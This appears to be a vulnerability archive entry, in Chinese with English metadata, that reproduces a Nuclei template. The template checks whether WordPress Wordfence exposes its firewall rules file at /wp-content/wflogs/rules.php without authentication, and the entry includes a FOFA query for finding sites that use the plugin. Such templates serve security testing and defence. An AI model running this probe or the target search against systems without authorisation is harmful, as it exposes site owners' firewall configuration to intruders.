---
title: 'wordfence-rules-disclosure: WordPress Wordfence - Rules File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: Wordfence
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-rules-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/1p2OgVtuLoBL7duoE1hUc0inFycA1pNPTHq_kGFDFS1Iq-O79_TokW4p0-YlIUZROYXrlpgrFui9jvl0VNlLun_PpW1VGrrFX3dlRmw8
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wordfence-rules-file-disclosure_28409
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-rules-disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/5cf5d032415d458b5d06dd5a0a5ebe9f36ca0fa1
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-rules-disclosure.yaml
---

# wordfence-rules-disclosure: WordPress Wordfence - Rules File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1p2OgVtuLoBL7duoE1hUc0inFycA1pNPTHq_kGFDFS1Iq-O79_TokW4p0-YlIUZROYXrlpgrFui9jvl0VNlLun_PpW1VGrrFX3dlRmw8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Wordfence
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Wordfence Security plugin for WordPress stores configuration files in the /wp-content/wflogs/ directory. These files may be accessible without authentication and can expose sensitive configuration data, firewall rules, attack logs, and internal paths.

## PoC

```yaml
id: wordfence-rules-disclosure

info:
  name: WordPress Wordfence - Rules File Disclosure
  author: ritikchaddha
  severity: medium
  description: |
    The Wordfence Security plugin for WordPress stores configuration files in the /wp-content/wflogs/ directory. These files may be accessible without authentication and can expose sensitive configuration data, firewall rules, attack logs, and internal paths.
  reference:
    - https://wordpress.org/support/topic/files-created-in-wflogs-before-plugin-activated/
    - https://forum.ait-pro.com/forums/topic/wordfence-firewall-wp-contentwflogsconfig-php-file-quarantined/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
    verified: true
    fofa-query: body="/plugins/wordfence"
  tags: wordpress,wp-plugin,wordfence,rules,disclosure,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/wflogs/rules.php"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "wfWAFrule"
          - "$this"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ef753bf30fc170ad0b50fcd0c4cfb940d715dc48f60f25aa04018de386d9901502210096a950b77bd0afeff6cab4d2c30dd50eae1fc1e3106912d603c6437bbe86f3b0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordfence-rules-disclosure-wordpress-wordfence-rules-file-disclosure.yaml`](../../pocs/2026/2026_wordfence-rules-disclosure-wordpress-wordfence-rules-file-disclosure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wordfence-rules-file-disclosure_28409
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-rules-disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/5cf5d032415d458b5d06dd5a0a5ebe9f36ca0fa1
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-rules-disclosure.yaml
